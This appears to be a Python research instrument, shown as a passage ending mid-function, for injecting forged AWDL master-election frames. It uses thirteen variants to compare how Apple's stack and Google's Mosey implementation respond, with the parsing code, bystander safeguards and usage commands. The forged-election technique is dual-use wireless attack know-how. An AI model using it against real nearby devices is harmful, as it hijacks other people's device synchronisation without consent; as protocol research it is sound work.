#!/usr/bin/env python3
"""Inject one crafted AWDL master-election frame variant, V0 to V12, and record
how each stack responds to it.

The instrument copies a genuine AWDL action frame off the air, rewrites its two
election records so that our own address claims mastery, applies exactly one
further change chosen by --variant, and transmits the result at a fixed rate for
a fixed duration. Both shipped implementations, Apple's AWDL stack and Google's
reimplementation in com.google.android.mosey, then receive a byte-identical
input, and the experiment reads back the state each one publishes in response.
Where one obeys a frame the other ignores, that is a measured divergence between
two implementations of the same protocol, and it is the point of the campaign.
One variant per process. session.py drives the whole plan.

FRAME STRUCTURE
    An AWDL action frame is a 24-byte 802.11 management header, a 16-byte AWDL
    fixed header, and then a chain of type-length-value elements. Elements
    therefore begin 40 bytes from the start of the frame (TLV_START). Each
    element is one type byte, a 16-bit little-endian length, then the value.
    Frame identification is (frame[0] & 0xFC) == 0xD0, addr3 equal to the AWDL
    BSSID 00:25:00:ff:94:73, and a body beginning 7f 00:17:f2 08.

    Two election records travel in every such frame and genuine devices keep
    them consistent, which is precisely why passive traces cannot say which one
    governs a decision.

      Element 5, the version-1 record, 21 bytes of value:
        offset  3   hop distance (1 byte)
        offset  5   elected leader address (6 bytes)
        offset 11   leader metric (u32 little-endian)
        offset 15   sender metric (u32 little-endian)

      Element 24, the version-2 record, 40 bytes of value:
        offset  0   elected leader address (6 bytes)
        offset  6   neighbour credited with that leader (6 bytes)
        offset 12   election counter (u32 little-endian)
        offset 16   hop distance (u32 little-endian)
        offset 20   leader metric (u32 little-endian)
        offset 24   sender metric (u32 little-endian)
        offset 36   sender counter (u32 little-endian)

    The hop distance is what tells a decision apart from a relay of somebody
    else's decision. Zero claims leadership, one records direct reception of the
    leader's own frame, and two records reception through a neighbour. The
    distinction between hop 1 and hop 2 carries the headline result: under V3
    the Android arm moves from direct adoption to relayed adoption.

    Other elements this file touches by number: 4 sync parameters, which carries
    a second copy of the channel schedule at value offset 33; 7 HT capabilities;
    18 channel sequence; 33 VHT capabilities; 2 DNS-SD service response, read
    only to recover the name a device advertises for itself.

THE VARIANTS
    Thirteen labels, V0 to V12. One line each, then the detail.

      V0   control, only the election records are rewritten
      V1   AWDL protocol version byte changed
      V2   AWDL protocol type byte changed
      V3   element 7 deleted, frame shortens
      V4   malformed element inserted ahead of every other element
      V5   unicast to an address the handset had already left
      V6   element 7 relabelled to an unassigned type, frame length unchanged
      V7   element 33 deleted instead of element 7
      V8   unicast to an address nobody has ever held
      V9   unicast to the other study device's address
      V10  the two election records disagree: record 24 wins, record 5 loses
      V11  the mirror: record 5 wins, record 24 loses
      V12  win the election, then publish a schedule pointing at another channel

    The campaign transmitted V0 to V6 and V10 to V12. V7, V8 and V9 are defined
    and buildable but were never put on the air, and V12 returned an
    inconclusive result. Those four are marked below and the paper claims no
    outcome for any of them. Do not read a blank as a negative.

    V0   control: nothing changed beyond the election records.
         perturbs  element 5 and element 24 only: leader address, hop distance
                   0, counter, leader metric and sender metric
         Apple     adopts the forged root
         Mosey     adopts it directly and publishes hop distance 1
         status    transmitted; both devices act on the copied frame, which is
                   what makes every other row interpretable

    V1   AWDL protocol version byte 0x10 to 0x20.
         perturbs  frame offset 29 (AWDL fixed header, version), one byte
         Apple     refuses
         Mosey     refuses
         status    transmitted; the same refusal on both stacks

    V2   AWDL protocol type byte 0x08 to 0x09.
         perturbs  frame offset 28 (AWDL fixed header, type), one byte
         Apple     refuses
         Mosey     refuses
         status    transmitted; the same refusal on both stacks. Note the
                   parser calibration below: a validator that insists on 0x08
                   discards the V2 frames it is meant to count

    V3   element 7 (HT capabilities) deleted entirely, so the frame shortens by
         3 + len(value).
         perturbs  the element chain: the type byte, both length bytes and the
                   whole value of element 7 are removed
         Apple     adopts the forged root directly
         Mosey     refuses the injected frame, logging every election element as
                   present and naming the absent capability element as the sole
                   reason, then adopts the same root once Apple relays it
         status    transmitted; the headline divergence. In the matrix burst
                   Apple named the forged root in 315 of 330 frames and Mosey in
                   252 of 264

    V4   a malformed element inserted ahead of every other element: type 0xFE
         with a declared length of 0xFFFF, which cannot fit.
         perturbs  three bytes inserted at frame offset 40, shifting the whole
                   chain
         Apple     refuses
         Mosey     refuses
         status    transmitted; the same refusal on both stacks. This variant is
                   the one whose chain is deliberately broken, so the builder's
                   own chain check is expected to fail for V4 and only for V4

    V5   unicast to a link-layer address the handset had already abandoned
         during its address rotation, eight minutes and twenty-one rotations
         earlier.
         perturbs  802.11 addr1, frame offsets 4 to 9
         Apple     reaches the forged root through Mosey rather than directly
         Mosey     acts on the frame directly and names the forged root at hop
                   distance 1 in every frame it publishes during the burst
         status    transmitted; a rotated address has stopped identifying the
                   handset's current transmissions while remaining an
                   authoritative destination for election input

    V6   element 7 relabelled to an unassigned type, 0x07 to 0xE0, with the
         value and every length left alone so the frame is exactly as long as
         the control.
         perturbs  one byte, the type byte of element 7
         Apple     applies a different rule to the same input and does not
                   refuse on this ground
         Mosey     refuses, 186 of 186 frames, after walking the complete chain
                   and classifying the relabelled element as Unknown(224) in the
                   same position with the same nine bytes
         status    transmitted, in a separate session. This is the row that
                   separates element identity from frame length: the chain
                   walked, every other element parsed, nothing got shorter, and
                   it was rejected anyway. The paper prints no Apple frame count
                   for this row

    V7   element 33 (VHT capabilities) deleted instead of element 7. A different
         radio-capability element of almost the same size, equally irrelevant to
         the election.
         perturbs  the element chain: element 33 removed in full
         Apple     no result
         Mosey     no result
         status    NEVER TRANSMITTED. Only Apple devices emit element 33
         (measured: 7235 of 7235 Apple frames carry it, 0 of 4851 Google
         frames), so the variant needs an Apple template, and the template
         chosen in the reported campaign did not carry one. The variant is left
         in place because it is the natural companion to V3 and V6, but nothing
         in the paper rests on it

    V8   unicast to an address neither device has ever held.
         perturbs  802.11 addr1, frame offsets 4 to 9, set to NEVER_OWNED
         Apple     no result
         Mosey     no result
         status    NEVER TRANSMITTED. Defined and buildable, and it is the clean
                   way to ask whether the destination is examined at all, but it
                   was not put on the air and no outcome is claimed for it

    V9   unicast to the other study device's address, a frame explicitly
         addressed to somebody else.
         perturbs  802.11 addr1, frame offsets 4 to 9, set to --other-mac
         Apple     no result
         Mosey     no result
         status    NEVER TRANSMITTED. Defined and buildable; no outcome is
                   claimed for it

    V10  the two election records are made to disagree: record 24 carries the
         winning metric and record 5 is dropped to a losing 60.
         perturbs  element 5 value offsets 11 and 15, set to 60, after
                   build_claim has already written the winning metric into both
         Apple     the paper reports no separate Apple arm for this row
         Mosey     adopts the forged master, then publishes the losing metric in
                   its own record
         status    transmitted. Requires --counter-delta -1: the counter exists
                   only in record 24 and is compared before the metric, so with
                   a winning counter the metric never gets a say and the row
                   means nothing

    V11  the mirror of V10: record 5 carries the winning metric of 900 and
         record 24 is dropped to a losing 60.
         perturbs  element 24 value offsets 20 and 24 set to 60, element 5 value
                   offsets 11 and 15 set to 900
         Apple     the paper reports no separate Apple arm for this row
         Mosey     adopts the forged master in 258 to 260 of about 265 frames,
                   then copies the losing 60 into its own record
         status    transmitted. Also requires --counter-delta -1. Taken with
                   V10: either record winning alone is sufficient, and the two
                   are never checked against each other

    V12  win the election, then publish a channel schedule pointing at a channel
         chosen by --chanseq-to.
         perturbs  every active slot of both copies of the schedule, the
                   standalone element 18 and the copy embedded in element 4 at
                   value offset 33, each in its own encoding. No length changes
         Apple     inconclusive
         Mosey     inconclusive
         status    transmitted but INCONCLUSIVE. The second adapter parked on
                   the target channel captured none of the injected frames in
                   any window, so it cannot be said whether either stack would
                   have followed the schedule. This is not a negative result and
                   must not be reported as one. Repeat with the second adapter
                   verified to be receiving on the target channel first

PARSER CALIBRATION
    Two corrections must be applied before any frame count from this campaign is
    quoted, and both are implemented here.

    The version-1 hop distance is at value offset 3, not 4 (T5_DISTANCE). On
    11,085 genuine frames carrying both records, offset 3 agrees with the
    record-24 distance in 100.0 per cent of cases against 52.4 per cent at
    offset 4. Frames built before the correction wrote the distance into a byte
    that was already zero, so the two records in our own forged frames disagreed
    with each other. Every reported count reads offset 3.

    The frame validator originally required the AWDL type byte to equal 0x08,
    which is the very byte V2 changes, so V2 frames vanished from the counts.
    Accepting both values recovers all 93. Separately, V4 shifts the element
    chain, so a strict walk misses the forged election record; a raw-byte
    recount recovers it in all 93 frames.

SAFETY
    This tool transmits. An accepted election claim takes over the AWDL
    synchronisation tree of every Apple device in radio range, not only the two
    devices under test, and there is no consent for that. classify_room()
    enforces the rule: an unidentified device that is both loud enough to reach
    and frequent enough to be a genuine bystander stops the run with exit code
    EXIT_UNSAFE. --allow-bystanders is the only override and must not be used
    unless every address printed in the roll call has been identified in person.

    Regulatory. The reported study injected at 1.00 dBm, which is 22 dB below
    the 23 dBm indoor ceiling in force for the channel used. This file does not
    set the transmit power: it radiates at whatever the interface is already set
    to, and session.py is what turns the radio down and refuses to continue if
    it cannot. If you drive matrix.py by hand, set the power yourself before the
    first --transmit run and never raise it. Both devices under test sit within
    30 cm of the aerial, so 1 dBm is ample.

REQUIREMENTS
    Python 3.8 or newer.
    scapy, for AsyncSniffer, conf and sendp. Without it the module will not
    import at all.
    A monitor-mode Wi-Fi adapter on Linux, already tuned to the channel under
    test. Linux only.
    Root, for the capture socket and for injection.
    An Apple device in range to supply the template frame, and the Android
    handset under test.
    --self-test needs none of that. It runs offline in under two seconds with
    the scapy stub in 10_offline_harness/stubs on PYTHONPATH.

USAGE
    python3 matrix.py --self-test
    sudo python3 matrix.py --iface IFACE --variant Vn [options]

    --iface and --variant are required. Without --transmit the tool listens,
    builds the frame, prints it and radiates nothing, which is how every variant
    should be checked before a session.

    A realistic dry run, then the same run for real:

      PYTHONPATH=../10_offline_harness/stubs python3 matrix.py --self-test

      sudo python3 matrix.py --iface wlan1 --variant V3 --outdir out \\
          --template-file out/template.bin --needs-tlv 5,7,18,24,33

      sudo python3 matrix.py --iface wlan1 --variant V3 --outdir out \\
          --template-file out/template.bin --needs-tlv 5,7,18,24,33 \\
          --our-mac 02:02:02:02:02:02 --metric 600 --counter-delta 5000 \\
          --rate-ms 300 --duration 30 --names-file out/names.json --transmit

    --template-file must be given to every variant of a session, or each run
    builds its own template from whatever it happened to hear and the runs are
    not comparable. --needs-tlv must list the union of what the whole plan
    needs, not just this variant.

    Outputs, all under --outdir: Vn_run.txt (a transcript of everything
    printed), Vn_frame.bin (the exact bytes built), Vn_manifest.json (what was
    transmitted, with start and end epochs), room.json (the bystander evidence)
    and, when a variant cannot be built, Vn_status.json.
"""
import sys
import site
# Injection needs root, and some distributions drop the invoking user's
# site-packages directory from sys.path under sudo. scapy is commonly installed
# there rather than system-wide, so the directory is appended explicitly. On a
# system where scapy is already importable this append changes nothing.
try:
    _user_site = site.getusersitepackages()
    if isinstance(_user_site, str):
        sys.path.append(_user_site)
    else:
        sys.path.extend(_user_site)
except Exception:
    pass
from scapy.all import AsyncSniffer, conf, sendp

import argparse
import json
import os
import struct
import threading
import time
from collections import Counter

AWDL_BSSID = bytes.fromhex("002500ff9473")
APPLE_OUI = bytes.fromhex("0017f2")
DOT11_HDR = 24
AWDL_HDR = 16
TLV_START = DOT11_HDR + AWDL_HDR
TLV_HDR = 3                       # one type byte plus a 16-bit little-endian length
FCS_LEN = 4                       # the 802.11 trailer the radio leaves on

# Measured over all twelve captures, 12,961 AWDL action frames. Once the
# radiotap-declared FCS is taken off, the bytes left after the last TLV are
# either none at all (5,764 frames: every Mosey frame, and Apple frames with no
# TLV 33) or exactly eight zero bytes (5,953 frames: Apple frames that carry
# TLV 33). No other value occurs anywhere. Sixteen is a generous ceiling.
MAX_PAD = 16
LISTEN_S = 20

# How loud a device has to be, in dB relative to the loudest thing in the room,
# before it is accepted that it could hear us. Transmission is at about 1 dBm,
# roughly a thousandth of a watt, from 30 cm away from the two devices under
# test, so reach is judged relative to the room rather than by absolute
# distance.
NEAR_DB = 25
# An unidentified device must also be heard at least this often, and hold at
# least a tenth of the traffic, before it can stop a session. The one genuine
# outsider observed in the campaign produced 15 frames in one second out of
# nine thousand, which is presence, not a bystander who could be affected.
MIN_BYSTANDER = 40


def classify_room(counts, metrics, names, sigs, ours_addr=(), our_mac=None):
    """Decide who is in the room. Pure, so it can be tested without a radio.

    counts     {address: number of frames heard from it}
    metrics    {address: the metric that address claims for ITSELF}
    names      {address: the name it broadcasts}
    sigs       {address: [dBm readings]}
    ours_addr  addresses already known to be ours, from the driver's roll call
    our_mac    the injector's own address

    Returns (ours, strangers, faint, rows). ours and strangers are sets of
    addresses; faint are addresses too quiet to be reachable; rows is one dict
    per address carrying the evidence behind its verdict, so the decision can be
    audited afterwards rather than taken on trust. Raises nothing, and an empty
    room is a valid input.

    Counting addresses would not answer the question, because both devices under
    test change their link-layer address every few seconds; one of them used 22
    addresses in eight minutes. So this counts devices, not addresses, on three
    rules, in order of how much they are worth trusting.

      1. A self metric of 1 or 2 is Google's stack. There is exactly one such
         device in the room and it is ours, however many addresses it wears.
      2. An address the driver has already attributed to us, by address.
      3. An Apple device within NEAR_DB of the loudest thing in the room, when
         it is the only such device AND no Apple device is known to be ours
         already. The devices under test sit 30 cm from the aerial and nobody
         else's does. The second condition is the one that is easy to miss:
         without it, the moment the driver names our own Apple device, the next
         Apple device becomes "the only one left" and is adopted, so handing the
         guard the truth would switch it off.

    A name is deliberately NOT a rule. If a name could confer ownership, and the
    driver passes every name it has heard including a stranger's, then a
    stranger can switch off the guard that exists to protect it simply by being
    called something. A name may raise confidence in an address that is already
    ours; it can never create one.

    Everything left over is judged on two things together, never one: it must
    carry at least a tenth of the traffic AND be heard at least MIN_BYSTANDER
    times, and be within NEAR_DB of the loudest device. A device too quiet to
    reach cannot be affected by a thousandth of a watt.
    """
    ours = set(ours_addr)
    if our_mac:
        ours.add(our_mac)
    med = {a: sorted(v)[len(v) // 2] for a, v in sigs.items() if v}
    loudest = max(med.values()) if med else None

    for a, m in metrics.items():
        if m is not None and m <= 2:
            ours.add(a)

    # Rule 3, and it applies only when it is genuinely unambiguous. Two
    # conditions, not one: it is not enough that exactly one unclaimed Apple
    # device is near the aerial, it must also not already be known which Apple
    # device is ours. Without the second condition, the moment the driver names
    # our own Apple device the NEXT Apple device becomes "the only one left" and
    # is adopted, so telling the guard the truth switches it off.
    apple_ours = any(metrics.get(a) is not None and metrics[a] >= 100
                     for a in ours)
    apple_near = [a for a, m in metrics.items()
                  if a not in ours and m is not None and m >= 100
                  and a in med and loudest is not None
                  and med[a] >= loudest - NEAR_DB]
    if len(apple_near) == 1 and not apple_ours:
        ours.add(apple_near[0])

    outsiders = {a: n for a, n in counts.items() if a not in ours}
    total = sum(outsiders.values()) or 1
    strangers, faint = set(), set()
    for a, n in outsiders.items():
        near = (a in med and loudest is not None and med[a] >= loudest - NEAR_DB)
        loud_enough = n >= MIN_BYSTANDER and n / total >= 0.10
        (strangers if (near and loud_enough) else faint).add(a)

    rows = []
    for a, n in sorted(counts.items(), key=lambda kv: -kv[1]):
        rows.append({
            "addr": a, "frames": n, "metric": metrics.get(a),
            "name": names.get(a), "dbm": med.get(a),
            "verdict": ("ours" if a in ours else
                        "STRANGER" if a in strangers else "faint"),
            "why": ("Google's stack, metric 1" if metrics.get(a, 99) <= 2 else
                    "given by the driver" if a in ours_addr else
                    "our injector" if a == our_mac else
                    "the only Apple device near the aerial" if a in ours else
                    "unidentified and close enough to be affected"
                    if a in strangers else
                    "unidentified but too faint to reach"),
        })
    return ours, strangers, faint, rows

# Four exit codes, and the caller must be able to tell them apart.
#
#   0  the run did what it was asked to do
#   1  the frame is broken, or the chain check refused it. Do not transmit
#   2  transmitting would not be safe: an unidentified device is in reach
#   3  this variant cannot be built from this template. Not a failure, and not
#      a reason to abandon the rest of the plan
#
# Collapsing 3 into 1 loses a whole session for one inapplicable variant, which
# is what happens when a plan of seven contains a V7 the template cannot serve.
EXIT_OK, EXIT_FAILED, EXIT_UNSAFE, EXIT_NA = 0, 1, 2, 3


class NotApplicable(Exception):
    """The template or the arguments do not admit this variant.

    Not a fault, not a failure, and never a reason to stop a session. No retry
    and no repair will change it: the frame we copied simply does not contain
    the block this variant edits.
    """

# offsets inside the AWDL fixed header, from the start of the 802.11 frame
OFF_CATEGORY = DOT11_HDR + 0      # 0x7f
OFF_TYPE     = DOT11_HDR + 4      # 0x08
OFF_VERSION  = DOT11_HDR + 5      # 0x10
OFF_SUBTYPE  = DOT11_HDR + 6      # 3 = Master Indication

T24_MASTER_MAC, T24_OTHER_MAC = 0, 6
T24_MASTER_COUNTER, T24_DISTANCE, T24_MASTER_METRIC = 12, 16, 20
T24_SELF_METRIC, T24_SELF_COUNTER = 24, 36
# Element 5 field offsets. THE HOP DISTANCE IS AT 3, NOT 4. This is the
# injector offset calibration, and it must be applied before any count from
# this campaign is quoted.
#
# Measured on 11,085 genuine frames carrying both election records: offset 3
# agrees with the element 24 distance on 11,080 of them, 100.0 per cent, and
# the five exceptions are transitional frames. Offset 4 agrees on 52.4 per
# cent, which is chance.
#
# Frames built before this correction wrote the distance at offset 4, a byte
# that was already zero, leaving element 5 declaring distance 1 while element
# 24 declared 0, so the two records of our own forged frames disagreed with
# each other. The error is in the stimulus and not in the measurement: every
# reported count reads a responding device's own frames at offset 3, and the
# same encoding was used for the control and for every variant of the matrix
# burst, so it cannot by itself separate V0 from V3. Re-running the control and
# V3 with the corrected builder is the natural confirmation.
T5_DISTANCE, T5_MASTER_MAC, T5_MASTER_METRIC, T5_SELF_METRIC = 3, 5, 11, 15

stats = Counter()
senders = Counter()
signals = {}               # sender -> list of dBm readings
self_metrics = {}          # sender -> its advertised self metric
peer_names = {}            # sender -> the name it advertises for itself
rejected = Counter()
state = {"template": None, "incumbent": None, "lock": threading.Lock()}


class Tee:
    """Everything printed also lands in a file, so nothing is terminal-only.

    Wraps stdout and stderr, so tracebacks and the sys.exit messages are
    captured too. That matters: a run that aborts is data about the abort.
    """

    def __init__(self, path):
        self.f = open(path, "a", buffering=1)
        self.term = sys.__stdout__

    def write(self, s):
        self.term.write(s)
        self.f.write(s)

    def flush(self):
        self.term.flush()
        self.f.flush()

    def isatty(self):
        return False


def radiotap_len(raw):
    """The length of the radiotap header at the front of a captured packet.

    raw     one captured packet, radiotap header first.

    Returns the header length in bytes, so raw[n:] is the 802.11 frame, or None
    if the first four bytes are not a plausible radiotap header. The length is a
    16-bit little-endian field at offset 2 and is variable: it is 36 bytes on the
    adapters used here, not the 8 a minimal header occupies, and assuming 8 is
    what leaves 28 bytes of radiotap in front of the 802.11 header and makes
    every later parse meaningless.
    """
    if len(raw) < 4:
        return None
    (ln,) = struct.unpack_from("<H", raw, 2)
    return ln if 8 <= ln <= len(raw) else None


def radiotap_flags(header):
    """The RADIOTAP_FLAGS byte of a radiotap header, or None if it is absent.

    header  the radiotap header alone, raw[:radiotap_len(raw)].

    Returns the one-byte FLAGS field, or None when the header does not carry it.
    Only bit 0x10 matters here: it says the driver left the four-byte FCS on the
    end of the 802.11 frame. It is set on every frame of every capture held for
    this study, from the Apple device and from the handset alike. The only
    frames in twelve captures that do not carry the field at all are our own
    injected ones, because the injector prepends a minimal 8-byte radiotap that
    declares nothing.

    The walk is done properly rather than assumed: bit 31 of each present word
    chains to another present word, and the TSFT field of bit 0 is 8 bytes and
    8-aligned, so FLAGS is not at a fixed offset.
    """
    if header is None or len(header) < 8:
        return None
    off = 4
    while True:                                   # walk the present bitmaps
        if off + 4 > len(header):
            return None
        word = struct.unpack_from("<I", header, off)[0]
        off += 4
        if not (word >> 31) & 1:
            break
    present = struct.unpack_from("<I", header, 4)[0]
    if not (present >> 1) & 1:                    # bit 1 is FLAGS
        return None
    if present & 1:                               # bit 0 is TSFT: 8 bytes, 8-aligned
        off += (-off) % 8
        off += 8
    return header[off] if off < len(header) else None


def radiotap_says_fcs(header):
    """True if the driver left the four-byte 802.11 FCS on the end of the frame.

    header  the radiotap header alone.

    Returns a bool. FLAGS bit 0x10 is the only bit consulted. A missing FLAGS
    field reads as False, which is the safe answer: nothing is stripped.
    """
    flags = radiotap_flags(header)
    return flags is not None and bool(flags & 0x10)


def is_awdl_action(frame):
    """True if this 802.11 frame is an AWDL vendor-specific action frame.

    frame   the 802.11 frame with the radiotap header already removed.

    Returns a bool. Four conditions, all of which must hold, because the first
    one alone matches every action frame on the channel:

      * (frame[0] & 0xFC) == 0xD0, type management, subtype action
      * addr3 at frame[16:22] is the AWDL BSSID 00:25:00:ff:94:73
      * the body at frame[24:] opens with category 0x7f, vendor specific
      * the vendor OUI is Apple's 00:17:f2 and the vendor type byte is 0x08

    The last check is the one V2 deliberately breaks, so a validator that
    insists on it silently discards the V2 frames the campaign is counting.
    """
    if len(frame) < TLV_START:
        return False
    if frame[0] & 0xFC != 0xD0:
        return False
    if frame[16:22] != AWDL_BSSID:
        return False
    body = frame[DOT11_HDR:]
    return body[0] == 0x7F and body[1:4] == APPLE_OUI and body[4] == 0x08


def tlv_walk(frame):
    """Walk the element chain of an AWDL frame once.

    frame   the 802.11 frame with radiotap and any FCS already removed.

    Returns (entries, end, note). entries is a list of
    (type, length, offset-of-the-type-byte), with offsets absolute within the
    frame and the walk starting at TLV_START, 40 bytes in. end is where the walk
    stopped, so frame[end:] is the trailer. note is "" for a clean walk or
    "OVERRUNS" if a declared length ran off the end of the frame, in which case
    the overrunning entry is the last one in the list.

    Three things stop the walk and only the last of them is an error.

      * Fewer than three bytes are left. Three is the smallest possible element
        header, so nothing can be parsed there.
      * A zero byte followed by a zero length with nothing but zeros to the end
        of the frame. That is the padding genuine senders put after their last
        element, not an element. Reading it as one blocks the whole campaign:
        the eight pad bytes on an Apple frame become two bogus "type 0 len 0"
        entries, and the FCS behind them becomes a third with a nonsense
        length. Measured: 11,906 zero-length type-0 entries across the twelve
        captures, not one of them ever followed by a real element.
      * A declared length that overruns. That is a genuinely broken chain and
        it is the case chain_ok exists to catch.

    Raises nothing. A runt or empty frame yields an empty entry list.
    """
    entries, i = [], TLV_START
    while i + TLV_HDR <= len(frame):
        t = frame[i]
        (ln,) = struct.unpack_from("<H", frame, i + 1)
        if t == 0 and ln == 0 and not any(frame[i:]):
            break                                 # trailing zero pad
        if i + TLV_HDR + ln > len(frame):
            entries.append((t, ln, i))
            return entries, i, "OVERRUNS"
        entries.append((t, ln, i))
        i += TLV_HDR + ln
    return entries, i, ""


def find_tlv(frame, want):
    """Locate one element by type.

    frame   the 802.11 frame, radiotap and FCS already removed.
    want    the element type number, e.g. 5, 7, 18, 24 or 33.

    Returns (value_offset, value_length), both absolute within the frame, or
    (None, None) if the element is not present. value_offset already skips the
    three-byte header, so frame[value_offset:value_offset + length] is the value.
    An overrunning final entry is never handed back, because its declared length
    is by definition not trustworthy.
    """
    entries, _, note = tlv_walk(frame)
    if note:
        entries = entries[:-1]        # never hand back an overrunning block
    for t, ln, off in entries:
        if t == want:
            return off + TLV_HDR, ln
    return None, None


def tlv_trailer(frame):
    """The bytes left after the walk stopped: padding, or something wrong.

    frame   the 802.11 frame. Returns a bytes object, empty when the chain ends
    exactly at the end of the frame. Genuine senders leave either nothing or
    eight zero bytes; anything else is a fault, and chain_ok is what judges it.
    """
    _, end, _ = tlv_walk(frame)
    return frame[end:]


def list_tlvs(frame):
    """Every (type, length, note) in the chain, for the verification printout.

    frame   the 802.11 frame. Returns a list of (type, length, note), in chain
    order, where note is "" except on the final entry of a chain that overruns,
    which carries "OVERRUNS".
    """
    entries, _, note = tlv_walk(frame)
    out = [(t, ln, "") for t, ln, _ in entries]
    if out and note:
        t, ln, _ = out[-1]
        out[-1] = (t, ln, note)
    return out


def mac(b):
    """Six bytes to the usual colon-separated lower-case text form."""
    return ":".join(f"{x:02x}" for x in b)


def decode(frame):
    """Read the election state a frame advertises.

    frame   the 802.11 frame, radiotap and FCS already removed.

    Returns a dict, or None when the frame carries no element 24 and there is
    therefore no election state to read. Fields, with the offsets they come
    from:

      sender        802.11 addr2, frame[10:16]
      dest          802.11 addr1, frame[4:10]
      type_byte     AWDL fixed header, frame offset 28
      version_byte  AWDL fixed header, frame offset 29
      subtype       AWDL fixed header, frame offset 30. 0 is a periodic sync
                    frame, 3 a master indication frame
      t24_len       declared length of element 24, 40 on a full record
      t5_len        declared length of element 5, 21 on a full record
      master        element 24 value offset 0, the elected leader
      counter       element 24 value offset 12, u32 little-endian
      distance      element 24 value offset 16, u32 little-endian
      metric        element 24 value offset 20, the leader's metric
      self_metric   element 24 value offset 24, the sender's own metric, or None
                    when the record is too short to hold it
      t5_master     element 5 value offset 5, present only if element 5 is
      t5_metric     element 5 value offset 11

    self_metric is the only field in the frame that says which platform sent it.
    Google's stack advertises 1, Apple sits in the 500s, and that is what lets
    the bystander check tell our own rotating addresses apart from a stranger.
    """
    o24, l24 = find_tlv(frame, 24)
    o5, l5 = find_tlv(frame, 5)
    if o24 is None:
        return None
    u32 = lambda off: struct.unpack_from("<I", frame, o24 + off)[0]
    d = {
        "sender": mac(frame[10:16]),
        "dest": mac(frame[4:10]),
        "type_byte": hex(frame[OFF_TYPE]),
        "version_byte": hex(frame[OFF_VERSION]),
        "subtype": frame[OFF_SUBTYPE],
        "t24_len": l24, "t5_len": l5,
        "master": mac(frame[o24:o24 + 6]),
        "counter": u32(T24_MASTER_COUNTER),
        "distance": u32(T24_DISTANCE),
        "metric": u32(T24_MASTER_METRIC),
        # A sender's own metric, as opposed to the metric of whoever it thinks
        # is master. Mosey always advertises 1. Apple sits in the 500s. It is
        # the only field in the frame that says which platform sent it, and it
        # is what lets the bystander check tell our own rotating addresses
        # apart from a genuine stranger.
        "self_metric": (u32(T24_SELF_METRIC)
                        if l24 is not None and l24 >= T24_SELF_METRIC + 4
                        else None),
    }
    if o5 is not None:
        d["t5_master"] = mac(frame[o5 + T5_MASTER_MAC:o5 + T5_MASTER_MAC + 6])
        d["t5_metric"] = struct.unpack_from("<I", frame, o5 + T5_MASTER_METRIC)[0]
    return d


def load_names():
    """The address-to-name map learnt earlier in this session, or empty."""
    if not ARGS.names_file or not os.path.exists(ARGS.names_file):
        return {}
    try:
        with open(ARGS.names_file) as f:
            return json.load(f)
    except (OSError, ValueError):
        return {}


def save_names(d):
    """Merge an address-to-name map into the session's names file.

    d   {address: name}. Written to --names-file, merged with whatever is
    already there, so a name heard in run 1 is still available in run 12. Only
    about one frame in five carries a name, so a single listening window may not
    see one. Silent on any I/O failure: losing the cache costs nothing.
    """
    if not ARGS.names_file or not d:
        return
    merged = load_names()
    merged.update(d)
    try:
        os.makedirs(os.path.dirname(ARGS.names_file) or ".", exist_ok=True)
        with open(ARGS.names_file, "w") as f:
            json.dump(merged, f, indent=1, sort_keys=True)
    except OSError:
        pass


_NAMING = ("_applicationservicepairing", "_appsvcprepair", "_companion-link",
           "_rdlink", "_airplay", "_raop", "_touch-able", "_sleep-proxy")


def _dns_labels(b):
    """The readable labels of a DNS name that must fill b exactly, or None.

    b   the name bytes and nothing else.

    Returns a list of decoded label strings, or None if the bytes do not form a
    name that lands exactly on the end of b. A label is a length byte followed
    by that many bytes; labels above 63 bytes, labels that run past the end and
    labels holding non-printable bytes all reject the whole name.

    0xC0xx is a two-byte reference to a suffix the frame does not spell out. It
    is counted but never expanded, and it does not end the name: AWDL puts them
    in the middle of a name as well as at the end.
    """
    out, i = [], 0
    while i < len(b):
        n = b[i]
        if n >= 0xC0:
            i += 2
            continue
        if n == 0:
            i += 1
            continue
        if n > 63 or i + 1 + n > len(b):
            return None
        lab = b[i + 1:i + 1 + n]
        if not all(32 <= c < 127 for c in lab):
            return None
        out.append(lab.decode())
        i += 1 + n
    return out if i == len(b) else None


def _dns_record(b):
    """The one DNS record inside an element 2 value, or None if it does not add up.

    b   the element 2 value bytes.

    Returns (labels, record_type, rdata) or None. Layout of the value:

        u16  size of (name + type byte)
        name           exactly that size, less the type byte
        u8   type      12 = PTR, 16 = TXT, 33 = SRV
        u16  size of rdata
        u16  unused
        rdata

    Both sizes are checked against each other and against the size of the
    block, and every byte must be accounted for. Nothing is ever recovered by
    stepping forward one byte and trying again.

    That stepping is what invents names out of an AirPlay service record: 0x1b
    is read as a label length, and the 27 bytes it eats are the low byte of port
    7000, the length byte of the next label, and 25 characters of a UUID. A port
    number is then reported as a device name, and the bystander check stops a
    session for a room that does not exist. The self-test holds a real instance
    of this record and requires it to yield no name.
    """
    if len(b) < 8:
        return None
    hdr = struct.unpack_from("<H", b, 0)[0]
    if hdr < 1 or 2 + hdr + 4 > len(b):
        return None
    labels = _dns_labels(b[2:2 + hdr - 1])
    if labels is None:
        return None
    i = 2 + hdr - 1
    rtype = b[i]
    rdlen = struct.unpack_from("<H", b, i + 1)[0]
    i += 5
    if i + rdlen != len(b):
        return None
    return labels, rtype, b[i:i + rdlen]


def peer_name(frame, weak=False):
    """The name a device advertises for itself, or None.

    frame   the 802.11 frame, radiotap and FCS already removed.
    weak    False returns the advertised device name, taken from a PTR record
            under one of the _NAMING service types. True returns the AirDrop
            service identifier instead, which is not a name but is the same
            string for every address one device wears during a session.

    Returns a string or None. Reads every element 2 in the frame, not only the
    first: an Apple device sends six of them and the name is not always in the
    first. Returns None rather than a guess, because a wrong name stops a
    session for a room that does not exist.

    Apple devices advertise a real name. Android advertises none over AWDL at
    all, so for the handset this correctly returns None and the handset is
    recognised by its self metric of 1 instead.
    """
    i, best = TLV_START, {}
    while i + TLV_HDR <= len(frame):
        t = frame[i]
        try:
            ln = struct.unpack_from("<H", frame, i + 1)[0]
        except struct.error:
            break
        if t == 0 and ln == 0 and not any(frame[i:]):
            break
        if i + TLV_HDR + ln > len(frame):
            break
        if t == 2:
            rec = _dns_record(frame[i + TLV_HDR:i + TLV_HDR + ln])
            if rec:
                labels, rtype, rdata = rec
                if rtype == 12:                       # PTR: service -> instance
                    tgt = _dns_labels(rdata)
                    if tgt:
                        named = any(x in _NAMING for x in labels)
                        best.setdefault(0 if named else 1, tgt[0])
        i += TLV_HDR + ln
